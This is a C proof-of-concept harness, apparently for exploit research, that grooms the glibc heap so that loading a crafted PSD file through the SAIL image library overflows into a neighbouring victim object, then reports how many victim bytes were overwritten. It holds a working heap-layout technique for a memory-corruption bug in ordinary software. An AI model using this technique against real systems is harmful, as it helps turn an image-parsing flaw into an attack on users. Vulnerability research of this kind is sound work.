/* sailpsd2shell scaled experiment: ordinary glibc consumer of the public
 * sail_load_from_file() API. A live heap object is placed immediately after a
 * freed 1024-byte slot that the decoder's 1024-byte pixel allocation reuses;
 * no allocator wrapper, interposition or synthetic slot is used. */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sail/sail.h>

#define PIXEL_REQUEST 1024
#define VICTIM_SIZE 2048

int main(int argc, char **argv)
{
    if (argc != 2) {
        fprintf(stderr, "usage: consumer-scale FILE.psd\n");
        return 2;
    }

    /* Allocation order matters: the reusable slot is below the live victim. */
    void *reusable = malloc(PIXEL_REQUEST);
    unsigned char *victim = malloc(VICTIM_SIZE);
    if (reusable == NULL || victim == NULL) return 3;
    memset(victim, 0x5a, VICTIM_SIZE);
    free(reusable);

    struct sail_image *image = NULL;
    sail_status_t st = sail_load_from_file(argv[1], &image);
    printf("rc=%d\n", (int)st);
    if (st == SAIL_OK && image != NULL) {
        printf("pixels=%p victim=%p delta=%ld w=%u h=%u\n",
               (void *)image->pixels, (void *)victim,
               (long)((unsigned char *)image->pixels - victim),
               image->width, image->height);
    }

    unsigned changed = 0;
    for (unsigned i = 0; i < 96; i++) {
        if (victim[i] != 0x5a) changed++;
    }
    printf("victim_changed_0_95=%u\n", changed);
    printf("victim_head=");
    for (unsigned i = 0; i < 64; i++) printf("%02x", victim[i]);
    printf("\n");
    printf("victim_clean=");
    int clean = 1;
    for (unsigned i = 0; i < VICTIM_SIZE; i++) {
        if (victim[i] != 0x5a) { clean = 0; break; }
    }
    printf("%d\n", clean);
    return st == SAIL_OK ? 0 : 1;
}
